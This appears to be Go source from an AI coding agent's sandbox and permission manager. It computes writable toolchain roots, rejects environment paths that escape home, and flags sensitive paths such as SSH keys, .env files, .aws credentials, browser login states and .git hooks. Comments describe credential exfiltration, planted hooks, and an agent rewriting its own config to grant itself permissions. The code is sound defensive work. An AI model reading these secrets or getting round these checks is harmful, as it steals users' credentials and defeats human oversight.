	}

	// Go standard library (GOROOT). Respect the env var; fall back to common
	// install directories when it is unset (the standard binary distribution
	// installs to /usr/local/go, while some Linux distros use /usr/lib/go).
	if goroot := strings.TrimSpace(os.Getenv("GOROOT")); goroot != "" {
		add(goroot)
	} else {
		add("/usr/local/go") // Official binary distribution
		add("/usr/lib/go")   // Some Linux distributions (e.g. Debian golang-go package)
	}

	if homeErr == nil {
		// Ruby gem installation directories.
		if gemHome := strings.TrimSpace(os.Getenv("GEM_HOME")); gemHome != "" {
			if isEnvCacheBaseValid(gemHome, home) {
				add(filepath.Clean(gemHome))
			}
		}
		if gemPath := strings.TrimSpace(os.Getenv("GEM_PATH")); gemPath != "" {
			for _, p := range filepath.SplitList(gemPath) {
				if p != "" && isEnvCacheBaseValid(p, home) {
					add(filepath.Clean(p))
				}
			}
		}
		add(filepath.Join(home, ".gem"))

		// PHP Composer cache (respect COMPOSER_HOME, fall back to defaults).
		if ch := strings.TrimSpace(os.Getenv("COMPOSER_HOME")); ch != "" && isEnvCacheBaseValid(ch, home) {
			add(filepath.Join(ch, "cache"))
		} else if ch == "" {
			add(filepath.Join(home, ".cache", "composer"))
			add(filepath.Join(home, ".composer")) // Older default location
		}
	}

	// System Ruby gem paths (Linux/macOS common install directories).
	add("/usr/lib/ruby/gems")
	add("/usr/local/lib/ruby/gems")

	// Java JDK/JRE system paths.
	if javaHome := strings.TrimSpace(os.Getenv("JAVA_HOME")); javaHome != "" {
		add(javaHome)
	}
	add("/usr/lib/jvm")                      // Linux OpenJDK
	add("/Library/Java/JavaVirtualMachines") // macOS JDK

	// Python site-packages — system and user-installed library directories.
	// System paths use glob to match versioned subdirectories (python3.12, etc.)
	// without hardcoding a specific Python version.
	if libDirs, err := filepath.Glob("/usr/lib/python3.*/site-packages"); err == nil {
		for _, d := range libDirs {
			add(d)
		}
	}
	if libDirs, err := filepath.Glob("/usr/local/lib/python3.*/site-packages"); err == nil {
		for _, d := range libDirs {
			add(d)
		}
	}
	if homeErr == nil {
		// User site-packages (PEP 370): ~/.local/lib/pythonX.Y/site-packages.
		if libDirs, err := filepath.Glob(filepath.Join(home, ".local", "lib", "python3.*", "site-packages")); err == nil {
			for _, d := range libDirs {
				add(d)
			}
		}
		// pyenv-installed Python shims and versions.
		add(filepath.Join(home, ".pyenv", "versions"))
	}
	// macOS Homebrew Python on ARM Macs.
	if libDirs, err := filepath.Glob("/opt/homebrew/lib/python3.*/site-packages"); err == nil {
		for _, d := range libDirs {
			add(d)
		}
	}

	// XDG_CACHE_HOME-based paths for tools that respect the XDG spec.
	// The base is validated (a stray XDG=/ or =$HOME must not widen the
	// boundary); home is best-effort here since UserHomeDir may fail.
	if xdgCache := strings.TrimSpace(os.Getenv("XDG_CACHE_HOME")); xdgCache != "" {
		if home, herr := os.UserHomeDir(); herr == nil && isEnvCacheBaseValid(xdgCache, home) {
			add(filepath.Join(xdgCache, "pip"))
			add(filepath.Join(xdgCache, "npm", "_cacache"))
		}
	}

	sort.Strings(roots)
	return roots
}

// userWritableRoots returns user-owned writable roots for sandbox confinement:
// generic caches (whole ~/.cache per explicit user request + UserCacheDir),
// toolchain version managers (nvm/vite-plus/volta/fnm/rvm/rbenv/rustup/
// sdkman/jenv, conda env+pkg dirs, dotnet/mono, haskell, julia), their env
// overrides (validated: non-system + strictly under home), and binary install
// destinations (~/.local/bin, ~/bin, ~/.cargo/bin, ~/go/bin + validated
// GOBIN/GOPATH bins). Separated from languageDepRoots so isImmutableReadRoot
// does not broaden to whole ~/.cache.
func userWritableRoots() []string {
	seen := make(map[string]struct{})
	var roots []string
	add := func(p string) {
		if p == "" || p == "/" {
			return
		}
		clean := filepath.Clean(p)
		if clean == "/" || clean == "." {
			return
		}
		if _, ok := seen[clean]; ok {
			return
		}
		seen[clean] = struct{}{}
		roots = append(roots, clean)
	}
	home, homeErr := os.UserHomeDir()

	// addHomeEnv grants an env-provided dir only when it is a valid direct
	// root (absolute, non-system, strictly below home — never $HOME itself —
	// and canonical-path clean: a symlink escaping home is rejected).
	// Invalid values are ignored, never granted.
	addHomeEnv := func(key string) {
		v := strings.TrimSpace(os.Getenv(key))
		if v == "" {
			return
		}
		if clean, ok := validatedHomeRoot(v, home); ok {
			add(clean)
		}
	}
	// addHomeEnvOrDefault grants the validated env dir, or the home-joined
	// default when the env var is unset (mirrors the CARGO_HOME pattern: a
	// set-but-invalid value grants nothing, not even the default).
	addHomeEnvOrDefault := func(key, def string) {
		if strings.TrimSpace(os.Getenv(key)) != "" {
			addHomeEnv(key)
			return
		}
		add(def)
	}
	// addHomeList grants each entry of a list env var (filepath.SplitList)
	// under the same direct-root + canonical-path validation.
	addHomeList := func(key string) {
		for _, p := range filepath.SplitList(strings.TrimSpace(os.Getenv(key))) {
			if p == "" {
				continue
			}
			if clean, ok := validatedHomeRoot(p, home); ok {
				add(clean)
			}
		}
	}

	// Generic cache roots — cross-platform.
	// os.UserCacheDir is canonical: darwin ~/Library/Caches, linux ~/.cache, windows %LOCALAPPDATA%.
	// On Linux it echoes XDG_CACHE_HOME verbatim, so an unvalidated add here
	// would let XDG_CACHE_HOME=$HOME (or /tmp/evil) bypass the boundary check
	// below. When the returned dir is the env value, validate it as a direct
	// root instead of trusting it.
	xdgCache := strings.TrimSpace(os.Getenv("XDG_CACHE_HOME"))
	if cacheDir, err := os.UserCacheDir(); err == nil && cacheDir != "" && cacheDir != "/" {
		clean := filepath.Clean(cacheDir)
		if xdgCache != "" && clean == filepath.Clean(xdgCache) {
			if homeErr == nil {
				if canonical, ok := validatedHomeRoot(clean, home); ok {
					add(canonical)
				}
			}
		} else if !isSystemRoot(clean) {
			add(clean)
		}
	}
	if xdgCache != "" {
		// XDG dir not echoed by UserCacheDir (darwin): grant when valid.
		// Strict direct-root validation: XDG_CACHE_HOME=$HOME must not grant
		// the entire home directory (needs home, so skipped when homeless).
		// Re-adding an already-covered dir is a harmless dedup no-op.
		if homeErr == nil {
			if clean, ok := validatedHomeRoot(xdgCache, home); ok {
				add(clean)
			}
		}
	} else if homeErr == nil {
		// Explicit /Users/james/.cache coverage when XDG_CACHE_HOME is unset —
		// on macOS UserCacheDir is ~/Library/Caches, so ~/.cache would otherwise be missing.
		// Whole ~/.cache is broader than targeted subdirs (browser/app caches) — intentional
		// tradeoff per user requirement.
		add(filepath.Join(home, ".cache"))
	}
	if homeErr == nil && runtime.GOOS == "darwin" {
		add(filepath.Join(home, "Library", "Caches"))
	}
	if homeErr == nil {
		// Targeted subdirs for tool caches that may live outside UserCacheDir.
		// Skipped when whole ~/.cache is already writable: the parent subpath
		// rule covers them, so emitting child rules only bloats the profile
		// and risks a missing-dir failure (e.g. ~/.cache/bun not yet created).
		dotCache := filepath.Clean(filepath.Join(home, ".cache"))
		if _, covered := seen[dotCache]; !covered {
			add(filepath.Join(home, ".cache", "go-build"))
			add(filepath.Join(home, ".cache", "uv"))
			add(filepath.Join(home, ".cache", "bun"))
			add(filepath.Join(home, ".cache", "yarn"))
		}
	}

	// User-owned binary install destinations — writable for `go install` / `cargo install`.
	if homeErr == nil {
		add(filepath.Join(home, ".local", "bin"))
		add(filepath.Join(home, "bin"))
		// Cargo bin — respect CARGO_HOME, but require home containment or non-system path.
		if ch := strings.TrimSpace(os.Getenv("CARGO_HOME")); ch != "" {
			clean := filepath.Clean(ch)
			if clean != "/" && !isSystemRoot(clean) && isUnderHomeStrict(clean, home) {
				add(filepath.Join(clean, "bin"))
			}
		} else {
			add(filepath.Join(home, ".cargo", "bin"))
		}
		// Go bin — GOBIN takes precedence; otherwise GOPATH/bin + ~/go/bin.
		// GOBIN is granted as-is, so it uses strict direct-root validation:
		// GOBIN=$HOME must not make the entire home directory writable
		// (GOPATH entries below only ever grant their bin/ child).
		if gobin := strings.TrimSpace(os.Getenv("GOBIN")); gobin != "" {
			if clean, ok := validatedHomeRoot(gobin, home); ok {
				add(clean)
			}
		} else if gp := strings.TrimSpace(os.Getenv("GOPATH")); gp != "" {
			for _, p := range filepath.SplitList(gp) {
				if p == "" {
					continue
				}
				clean := filepath.Clean(p)
				if clean == "/" || isSystemRoot(clean) || !isUnderHomeStrict(clean, home) {
					continue
				}
				add(filepath.Join(clean, "bin"))
			}
			add(filepath.Join(home, "go", "bin"))
		} else {
			add(filepath.Join(home, "go", "bin"))
		}
		// Go build cache override — the default (~/.cache/go-build) is already
		// covered by the whole-~/.cache rule above.
		addHomeEnv("GOCACHE")

		// Node.js version managers and runtimes — toolchains install outside
		// the cache dirs, so `nvm install` / `volta install` / `fnm install`
		// and bun/deno/pnpm setup fail under sandbox without explicit roots.
		addHomeEnvOrDefault("NVM_DIR", filepath.Join(home, ".nvm"))
		// Vite+ toolchain manager — owns node versions, shims, and caches
		// (bins/, current, cache/) outside the cache dirs. Newer layouts use
		// the XDG data dir; VP_HOME relocates the whole manager and the
		// VP_*_DIR vars relocate individual dirs (all validated home-contained).
		if strings.TrimSpace(os.Getenv("VP_HOME")) != "" {
			addHomeEnv("VP_HOME")
		} else {
			add(filepath.Join(home, ".vite-plus"))
			add(filepath.Join(home, ".local", "share", "vite-plus"))
		}
		addHomeEnv("VP_BIN_DIR")
		addHomeEnv("VP_DATA_DIR")
		addHomeEnv("VP_CACHE_DIR")
		addHomeEnvOrDefault("BUN_INSTALL", filepath.Join(home, ".bun"))
		addHomeEnvOrDefault("DENO_INSTALL", filepath.Join(home, ".deno"))
		addHomeEnv("DENO_DIR")
		addHomeEnvOrDefault("VOLTA_HOME", filepath.Join(home, ".volta"))
		addHomeEnvOrDefault("FNM_DIR", filepath.Join(home, ".fnm"))
		if strings.TrimSpace(os.Getenv("PNPM_HOME")) != "" {
			addHomeEnv("PNPM_HOME")
		} else if runtime.GOOS == "darwin" {
			add(filepath.Join(home, "Library", "pnpm"))
		} else {
			add(filepath.Join(home, ".local", "share", "pnpm"))
		}
		// uv cache default lives under ~/.cache (covered above); managed
		// Pythons default outside it — honor overrides or platform defaults.
		addHomeEnv("UV_CACHE_DIR")
		if strings.TrimSpace(os.Getenv("UV_PYTHON_INSTALL_DIR")) != "" {
			addHomeEnv("UV_PYTHON_INSTALL_DIR")
		} else if runtime.GOOS == "darwin" {
			add(filepath.Join(home, "Library", "Application Support", "uv", "python"))
		} else {
			add(filepath.Join(home, ".local", "share", "uv", "python"))
		}

		// Ruby version managers — rubies, gemsets, and shims live under home.
		addHomeEnvOrDefault("rvm_path", filepath.Join(home, ".rvm"))
		addHomeEnvOrDefault("RBENV_ROOT", filepath.Join(home, ".rbenv"))
		addHomeEnvOrDefault("JENV_ROOT", filepath.Join(home, ".jenv"))

		// Rust toolchain manager — `rustup update` writes toolchains outside
		// the cargo registry/bin roots covered above.
		addHomeEnvOrDefault("RUSTUP_HOME", filepath.Join(home, ".rustup"))

		// Conda — environment + package caches plus the active prefix.
		// Install roots (~/miniconda3 etc.) are deliberately NOT added: they
		// bundle interpreters and packages, and envs belong in CONDA_ENVS_PATH.
		add(filepath.Join(home, ".conda"))
		addHomeList("CONDA_ENVS_PATH")
		addHomeList("CONDA_PKGS_DIRS")
		addHomeEnv("CONDA_PREFIX")

		// npm — whole ~/.npm (languageDepRoots covers only _cacache; npx's
		// _npx and _logs live alongside it and stay denied without the parent).
		add(filepath.Join(home, ".npm"))

		// .NET / Mono — NuGet global packages, dotnet CLI home, mono registry.
		// The system Mono framework stays read-only (sdk installs need
		// elevation and are out of sandbox scope).
		addHomeEnvOrDefault("NUGET_PACKAGES", filepath.Join(home, ".nuget", "packages"))
		addHomeEnvOrDefault("DOTNET_CLI_HOME", filepath.Join(home, ".dotnet"))
		addHomeEnv("DOTNET_ROOT")
		add(filepath.Join(home, ".mono"))

		// JVM — sdkman (JDK/Gradle/Maven versions), sbt/ivy/coursier state,
		// whole ~/.m2 (settings.xml + wrapper dists alongside the repository
		// covered in languageDepRoots) and whole gradle home (daemons/logs
		// alongside caches).
		addHomeEnvOrDefault("SDKMAN_DIR", filepath.Join(home, ".sdkman"))
		add(filepath.Join(home, ".sbt"))
		add(filepath.Join(home, ".ivy2"))
		add(filepath.Join(home, ".coursier"))
		add(filepath.Join(home, ".m2"))
		if strings.TrimSpace(os.Getenv("GRADLE_USER_HOME")) != "" {
			addHomeEnv("GRADLE_USER_HOME")
		} else {
			add(filepath.Join(home, ".gradle"))
		}
		addHomeEnv("COURSIER_CACHE")

		// Python — broaden pyenv to the whole root (shims/ rehash + download
		// cache, not just versions/), pipenv/virtualenvwrapper homes, poetry.
		add(filepath.Join(home, ".pyenv"))
		if strings.TrimSpace(os.Getenv("WORKON_HOME")) != "" {
			addHomeEnv("WORKON_HOME")
		} else {
			add(filepath.Join(home, ".local", "share", "virtualenvs"))
			add(filepath.Join(home, ".virtualenvs"))
		}
		if strings.TrimSpace(os.Getenv("POETRY_HOME")) != "" {
			addHomeEnv("POETRY_HOME")
		} else if runtime.GOOS == "darwin" {
			add(filepath.Join(home, "Library", "Application Support", "pypoetry"))
		} else {
			add(filepath.Join(home, ".local", "share", "pypoetry"))
		}

		// Julia depot (packages + environments), Terraform plugin cache,
		// Haskell toolchains.
		if strings.TrimSpace(os.Getenv("JULIA_DEPOT_PATH")) != "" {
			addHomeList("JULIA_DEPOT_PATH")
		} else {
			add(filepath.Join(home, ".julia"))
		}
		addHomeEnv("TF_PLUGIN_CACHE_DIR")
		add(filepath.Join(home, ".terraform.d"))
		add(filepath.Join(home, ".ghcup"))
		add(filepath.Join(home, ".cabal"))
		add(filepath.Join(home, ".stack"))

		// Mobile / misc ecosystems — Android SDK, Dart pub cache, pipx venvs,
		// npm global prefix, R libs, Elixir hex/mix, asdf/mise shims.
		if strings.TrimSpace(os.Getenv("ANDROID_HOME")) != "" {
			addHomeEnv("ANDROID_HOME")
		} else if runtime.GOOS == "darwin" {
			add(filepath.Join(home, "Library", "Android", "sdk"))
		} else {
			add(filepath.Join(home, "Android", "Sdk"))
		}
		addHomeEnvOrDefault("PUB_CACHE", filepath.Join(home, ".pub-cache"))
		addHomeEnvOrDefault("PIPX_HOME", filepath.Join(home, ".local", "share", "pipx"))
		addHomeEnvOrDefault("NPM_CONFIG_PREFIX", filepath.Join(home, ".npm-global"))
		addHomeList("R_LIBS")
		addHomeList("R_LIBS_USER")
		addHomeEnvOrDefault("MIX_HOME", filepath.Join(home, ".mix"))
		addHomeEnvOrDefault("HEX_HOME", filepath.Join(home, ".hex"))
		addHomeEnvOrDefault("ASDF_DIR", filepath.Join(home, ".asdf"))
		addHomeEnvOrDefault("MISE_DATA_DIR", filepath.Join(home, ".local", "share", "mise"))
	}

	sort.Strings(roots)
	return roots
}

func isSystemRoot(p string) bool {
	clean := filepath.Clean(p)
	if clean == "/usr" || clean == "/opt" || clean == "/System" || clean == "/Library" {
		return true
	}
	if strings.HasPrefix(clean, "/usr/") || strings.HasPrefix(clean, "/opt/") {
		return true
	}
	if strings.HasPrefix(clean, "/System/") || strings.HasPrefix(clean, "/Library/") {
		return true
	}
	// Windows system roots are not relevant here; isSystemRoot is Unix-focused.
	return false
}

func isUnderHomeStrict(p, home string) bool {
	if p == home {
		return true
	}
	return pathUnderRoot(p, home)
}

// isDirectEnvRootValid reports whether an env-provided dir may be granted as a
// writable root as-is: absolute, non-system, neither / nor $HOME itself, and
// strictly below $HOME. Equal-to-home (or parent/relative) values are rejected
// so a stray GOBIN=$HOME or XDG_CACHE_HOME=$HOME cannot make the entire home
// directory writable. Callers that append a safe child (e.g. $CARGO_HOME/bin,
// $GOPATH/bin) keep using isUnderHomeStrict, where equal-home only grants the
// child.
func isDirectEnvRootValid(p, home string) bool {
	if p == "" || !filepath.IsAbs(p) {
		return false
	}
	clean := filepath.Clean(p)
	if clean == "/" || clean == filepath.Clean(home) || isSystemRoot(clean) {
		return false
	}
	return pathUnderRoot(clean, home)
}

// validatedHomeRoot enforces the canonical-path policy for env-provided
// roots: a path lexically under $HOME that is a symlink to /tmp (or anywhere
// outside home) must not be granted. When the path exists, the symlink-resolved
// canonical path must itself pass direct-root validation, and the canonical
// path is what gets granted; when it does not exist yet there is nothing to
// escape through, so the lexical path is granted (a missing dir is skipped by
// the sandbox backends until created).
func validatedHomeRoot(p, home string) (string, bool) {
	clean := filepath.Clean(p)
	if !isDirectEnvRootValid(clean, home) {
		return "", false
	}
	canonical, err := filepath.EvalSymlinks(clean)
	if err != nil {
		return clean, true
	}
	homeCanonical, herr := filepath.EvalSymlinks(home)
	if herr != nil {
		homeCanonical = home
	}
	if !isDirectEnvRootValid(canonical, homeCanonical) {
		return "", false
	}
	return canonical, true
}

// isEnvCacheBaseValid validates env-provided language-cache bases
// (npm/pip/yarn/cargo/gradle/composer/gem overrides): absolute, not the
// filesystem root, not $HOME itself, and outside system dirs. Unlike direct
// tool roots it may live outside $HOME (CI caches on scratch volumes such as
// PIP_CACHE_DIR=/tmp/pip stay usable), yet a stray =/ or =$HOME value must
// never widen the boundary to the whole disk or home.
func isEnvCacheBaseValid(p, home string) bool {
	if p == "" || !filepath.IsAbs(p) {
		return false
	}
	clean := filepath.Clean(p)
	if clean == "/" || clean == filepath.Clean(home) || isSystemRoot(clean) {
		return false
	}
	return true
}

// isImmutableReadRoot reports whether rawPath lies within a known read-only,
// developer-trusted root (currently the Go module cache and other language
// dependency caches). Used to auto-allow read-only tools out-of-scope without
// consulting the permission model — listing or reading a cached dependency is
// benign and must not require a prompt.
func isImmutableReadRoot(rawPath string) bool {
	absPath, err := filepath.Abs(rawPath)
	if err != nil {
		return false
	}
	clean := filepath.Clean(absPath)
	for _, root := range languageDepRoots() {
		if pathUnderRoot(clean, filepath.Clean(root)) {
			return true
		}
	}
	return false
}

// allArgsAreTempDirs checks if all arguments in a bash command that look like
// absolute file paths are within temp directories. This allows commands like "ls /tmp"
// or "cat /tmp/foo.txt" to be auto-allowed.
func allArgsAreTempDirs(cmdWords []string) bool {
	if len(cmdWords) < 2 {
		return false
	}
	hasPathArg := false
	// Skip the command itself (first word)
	for _, arg := range cmdWords[1:] {
		// Skip flags (start with -)
		if strings.HasPrefix(arg, "-") {
			continue
		}
		// Skip output redirections (handled separately)
		if arg == ">" || arg == ">>" || arg == "1>" || arg == "2>" {
			continue
		}
		// Only check absolute paths (must start with /)
		if strings.HasPrefix(arg, "/") {
			hasPathArg = true
			if !isTempDir(arg) {
				return false
			}
		}
	}
	// Only allow if there was at least one absolute path arg and all were temp dirs
	return hasPathArg
}

func isSensitivePath(path string) bool {
	return isSecretMaterialPath(path) || isRepoMetadataPath(path) || isLoginStatePath(path, "")
}

// loginStateSegment is the data-dir-relative location of the browser login
// states: <paths.GlobalDataDir()>/browse/login-states. It is the twin of
// internal/boxsession (loginStateDirName, DefaultLoginStateDir) and of the
// segment matcher in internal/redact (isLoginStateSegments). This package does
// not import boxsession, so TestLoginStateDirMatchesBoxsession pins the two
// definitions together by reading the boxsession source; the redact twin is
// pinned by TestLoginStateRedactTwinAgrees.
const loginStateSegment = "browse/login-states"

// loginStateDir resolves the login-state directory the way the auth path is
// resolved: through paths.GlobalDataDir, so the platform split and XDG handling
// are the same as auth.json's.
func loginStateDir() (string, error) {
	base, err := paths.GlobalDataDir()
	if err != nil {
		return "", err
	}
	return filepath.Join(base, filepath.FromSlash(loginStateSegment)), nil
}

// loginStateRoots returns the absolute forms the login-state directory can be
// matched under: the lexical path and its symlink-resolved form (macOS
// /var vs /private/var, a symlinked data dir). When the data dir cannot be
// resolved, it returns nil and the segment rule in isLoginStatePath still
// applies.
func loginStateRoots() []string {
	dir, err := loginStateDir()
	if err != nil {
		return nil
	}
	roots := []string{filepath.Clean(dir)}
	if r, ok := resolveForScopeCheck(dir); ok && r != roots[0] {
		roots = append(roots, r)
	}
	return roots
}

// isLoginStatePath reports whether p names the browser login-state directory or
// anything beneath it. p is resolved against workDir when relative. Two rules
// are OR-ed:
//
//   - segment: the cleaned path contains browse/login-states at a path-segment
//     boundary, wherever it lives. Like auth.json's basename rule this catches
//     ~/…, $HOME/… spellings and relative paths the resolver cannot anchor.
//   - resolved: the resolved path (and its symlink-resolved form) sits under the
//     login-state directory.
//
// Both reject browse/login-states-old, so only the directory tree is caught.
func isLoginStatePath(p, workDir string) bool {
	if p == "" {
		return false
	}
	if loginStateSegmentHitFold(filepath.ToSlash(filepath.Clean(p)), loginStateCaseFold()) {
		return true
	}
	return loginStateResolvedHit(resolvePath(p, workDir), loginStateRoots())
}

// loginStateResolvedHit is the resolved half of isLoginStatePath, split out so
// a whole-line scan can resolve roots once rather than once per word.
func loginStateResolvedHit(resolved string, roots []string) bool {
	return loginStateResolvedHitFold(resolved, roots, loginStateCaseFold())
}

// loginStateResolvedHitFold is loginStateResolvedHit with the case fold explicit.
// pathUnderRoot folds only on windows, so darwin needs the fold passed in here.
func loginStateResolvedHitFold(resolved string, roots []string, fold bool) bool {
	if resolved == "" || !filepath.IsAbs(resolved) || len(roots) == 0 {
		return false
	}
	cands := []string{filepath.Clean(resolved)}
	if r, ok := resolveForScopeCheck(resolved); ok && r != cands[0] {
		cands = append(cands, r)
	}
	for _, c := range cands {
		for _, r := range roots {
			if pathUnderRootFold(c, r, fold) {
				return true
			}
		}
	}
	return false
}

// loginStateToolPaths returns every path a path-scoped tool call names:
// path/file_path, a glob or list pattern, multi_file_edit's edits[].path, and
// apply_patch's file headers. The generic extractPathFromArgs returns nothing
// for multi_file_edit and apply_patch, which is why they need this. ok is false
// when the arguments do not parse or a field has the wrong JSON type. The paths
// returned are whatever decoded, so callers check them whatever ok is.
func loginStateToolPaths(toolName string, args json.RawMessage) (out []string, ok bool) {
	var params struct {
		Path       string `json:"path"`
		FilePath   string `json:"file_path"`
		Pattern    string `json:"pattern"`
		PatchText  string `json:"patchText"`
		ImagePath  string `json:"image_path"`
		OutputPath string `json:"output_path"`
		Edits      []struct {
			Path string `json:"path"`
		} `json:"edits"`
	}
	ok = true
	if err := json.Unmarshal(args, &params); err != nil {
		// A field of the wrong JSON type (e.g. "path":5) does not stop Unmarshal:
		// it keeps decoding the other fields and returns *UnmarshalTypeError. The
		// tool decodes the same way, so the paths that did decode still name what
		// it writes. They are returned with ok=false.
		var typeErr *json.UnmarshalTypeError
		if !errors.As(err, &typeErr) {
			return nil, false
		}
		ok = false
	}
	add := func(p string) {
		if p != "" {
			out = append(out, p)
		}
	}
	add(params.Path)
	add(params.FilePath)
	// imagegen/ocr read image_path and every media tool writes output_path, so
	// these tools can name a login-state file even though they are not
	// pathScopedTools.
	add(params.ImagePath)
	add(params.OutputPath)
	if toolName == "glob" || toolName == "list" {
		add(params.Pattern)
	}
	for _, e := range params.Edits {
		add(e.Path)
	}
	if toolName == "apply_patch" {
		for _, line := range strings.Split(params.PatchText, "\n") {
			t := strings.TrimSpace(line)
			for _, marker := range []string{"*** Add File:", "*** Update File:", "*** Delete File:", "*** Move to:"} {
				if rest, found := strings.CutPrefix(t, marker); found {
					add(strings.TrimSpace(rest))
				}
			}
		}
	}
	return out, ok
}

// loginStateToolHit returns the first login-state path a path-scoped tool call
// names, or "". The decoded paths are checked whatever ok is. Unparseable
// arguments that mention the directory also hit, so a malformed call cannot slip
// past by being malformed.
func (pm *PermissionManager) loginStateToolHit(toolName string, args json.RawMessage) string {
	paths, ok := loginStateToolPaths(toolName, args)
	for _, p := range paths {
		if isLoginStatePath(p, pm.relBase()) {
			return p
		}
	}
	if !ok && mentionsLoginStates(string(args)) {
		return "unparseable arguments naming " + loginStateSegment
	}
	return ""
}

// mentionsLoginStates reports whether text names the login-state directory
// literally, at a boundary: browse/login-states followed by end-of-text, "/", or
// a non-name byte. browse/login-states-old does not match. It is the fail-closed
// check for spellings no resolver can expand ($HOME, ${XDG_DATA_HOME}, a
// variable, the body of python -c).
func mentionsLoginStates(text string) bool {
	return mentionsLoginStatesFold(text, loginStateCaseFold())
}

func loginStateNameByte(b byte) bool {
	return b == '-' || b == '_' || b == '.' ||
		(b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9')
}

// loginStateBashHit reports the first login-state target a bash line names, or
// "". It is a whole-line scan, not a per-fragment one, for three reasons:
//
//   - A `cd` into the directory carries its cwd into later fragments, so
//     `cd <dir> && cat x.json` resolves x.json inside the directory.
//   - Every word is checked, not only the words extractBashCommandPaths
//     recognises, along with redirections, stdin redirects and env values.
//   - The raw line is scanned literally first, so $HOME and quoted spellings are
//     caught even where the parser cannot expand them.
//
// A parse failure falls back to a whitespace split of the line.
func (pm *PermissionManager) loginStateBashHit(command string) string {
	if mentionsLoginStates(command) {
		return "command names " + loginStateSegment
	}
	roots := loginStateRoots()
	fold := loginStateCaseFold()
	hit := func(p, cwd string) bool {
		if loginStateSegmentHitFold(filepath.ToSlash(filepath.Clean(p)), fold) {
			return true
		}
		return loginStateResolvedHitFold(resolvePath(p, cwd), roots, fold)
	}
	parseTarget := command
	if header, docs := extractHeredocs(command); len(docs) > 0 {
		parseTarget = header
	}
	parsed, err := parseShellCommandLine(parseTarget)
	if err != nil {
		for _, f := range splitShellFields(command) {
			if hit(f, pm.relBase()) {
				return f
			}
		}
		return ""
	}
	cwd := pm.relBase()
	for _, c := range parsed {
		words := c.cmdWords
		if len(words) > 0 && (words[0] == "cd" || words[0] == "pushd") {
			target := "~"
			for _, w := range words[1:] {
				if !strings.HasPrefix(w, "-") {
					target = w
					break
				}
			}
			cwd = resolvePath(target, cwd)
			if loginStateResolvedHitFold(cwd, roots, fold) {
				return cwd
			}
			continue
		}
		cands := make([]string, 0, len(words)+len(c.redirections)+len(c.stdinRedirections)+len(c.envVars))
		cands = append(cands, c.redirections...)
		cands = append(cands, c.stdinRedirections...)
		cands = append(cands, words...)
		for _, e := range c.envVars {
			if _, v, ok := strings.Cut(e, "="); ok {
				cands = append(cands, v)
			}
		}
		for _, p := range cands {
			if p != "" && hit(p, cwd) {
				return p
			}
		}
	}
	return ""
}

// isSecretMaterialPath reports whether path names credential-bearing material:
// secret dotfiles, .env variants, SSH private-key filenames, certificate/key
// files, and the AWS credentials directory. Reads and writes of these are
// sensitive in every mode — a read can exfiltrate a credential, which is why
// the sandbox carve-out does not exempt them for read-only commands.
func isSecretMaterialPath(path string) bool {
	clean := filepath.ToSlash(filepath.Clean(path))
	base := filepath.Base(clean)

	// Exact match sensitive filenames
	sensitiveBases := []string{".env", ".netrc", ".npmrc", ".pypirc"}
	for _, s := range sensitiveBases {
		if base == s {
			return true
		}
	}

	// .env.* variants — only flag files that typically carry actual secrets.
	// Safe template/sample files that are committed to git and contain only
	// dummy values are excluded.
	if strings.HasPrefix(base, ".env.") {
		safeVariants := []string{".env.example", ".env.sample", ".env.template", ".env.dist"}
		for _, safe := range safeVariants {
			if base == safe {
				return false
			}
		}
		return true
	}

	// SSH keys
	sshKeyBases := []string{"id_rsa", "id_ed25519", "id_ecdsa", "id_dsa"}
	for _, k := range sshKeyBases {
		if base == k {
			return true
		}
	}

	// Certificate/key files
	certSuffixes := []string{".pem", ".key", ".p12", ".pfx", ".secrets"}
	for _, suffix := range certSuffixes {
		if strings.HasSuffix(base, suffix) {
			return true
		}
	}

	// Paths under sensitive directories holding credentials
	return pathUnderSensitiveDir(clean, ".aws/")
}

// isRepoMetadataPath reports whether path is inside a repository-metadata
// directory whose WRITE is dangerous but whose READ is ordinary repo
// inspection: a planted .git/hooks/* executes on the next git command, and a
// planted .github/workflows/* runs in CI — both stay inside the workdir, so
// the sandbox OS write-wall cannot constrain them. Reading or listing them
// (ls .git/, cat .git/config) leaks no credential and is allowed
// deterministically in normal mode, so isSensitivePath flags them as a whole
// while the sandbox carve-out splits read from write (see sandboxSensitivePath).
func isRepoMetadataPath(path string) bool {
	clean := filepath.ToSlash(filepath.Clean(path))
	return pathUnderSensitiveDir(clean, ".git/") || pathUnderSensitiveDir(clean, ".github/workflows/")
}

// pathUnderSensitiveDir applies the directory-containment rule used by the
// sensitive-dir check: a trailing-slash dir name matches the directory itself
// and everything beneath it.
func pathUnderSensitiveDir(clean, dir string) bool {
	return strings.Contains("/"+clean+"/", "/"+dir) || strings.HasPrefix(clean, dir)
}

// sensitiveSandboxDecision implements the sandbox-mode sensitive-set carve-out
// (INDEX Decision 3): in sandbox mode the YOLO-style auto-allow does NOT extend
// to the sensitive set. It returns an ASK decision (routed to the auto-
// permission judge when auto is on, else a human prompt — sandbox never
// disables auto, Decision 9) when the command statically touches:
//
//   - ocode's auth.json (read or write) — the agent never legitimately needs it
//   - the cloud connector store (cloud-connectors/, storage-connectors.json,
//     cloudconnect-secrets.enc), read or write — OAuth tokens and static keys
//   - ocode's global config dir (WRITE only) — guards the agent
//     silently self-granting a permission rule by rewriting its own config
//   - secret material (isSecretMaterialPath: ~/.ssh, .env and friends, keys,
//     certs, .aws/) read or write — a read can exfiltrate a credential
//   - repo-metadata dirs (isRepoMetadataPath: .git/, .github/workflows/) on
//     WRITE only — a planted hook/workflow runs arbitrary code and stays
//     inside the workdir, where the OS write-wall is blind. Reading/listing
//     them (ls .git/, cat .git/config) is ordinary repo inspection and
//     auto-allows, matching normal mode.
//
// Ordinary writes under the shared data dir (~/.local/share/opencode,
// including project/**) are NOT sensitive and auto-allow in sandbox; only
// auth.json, the browser login-state tree and the cloud connector store
// (cloud-connectors/, storage-connectors.json, cloudconnect-secrets.enc) stay Ask.
//
// It returns nil when no sensitive target is statically found, letting the
// caller auto-allow. Static extraction can't see a read hidden inside an
// interpreter (`python -c`); that residual is documented (Part 04). The OS
// write-wall does not protect this set (auth.json/ssh are globally readable,
// config/.env sit in writable roots), so the permission layer is the gate.
func (pm *PermissionManager) sensitiveSandboxDecision(command string, args json.RawMessage) *PermissionDecision {
	// Only meaningful in sandbox mode; never applies in normal/yolo/locked.
	if pm.mode != PermissionModeSandbox {
		return nil
	}

	targets, writeTargets := sandboxSensitiveTargets(command, pm.relBase())
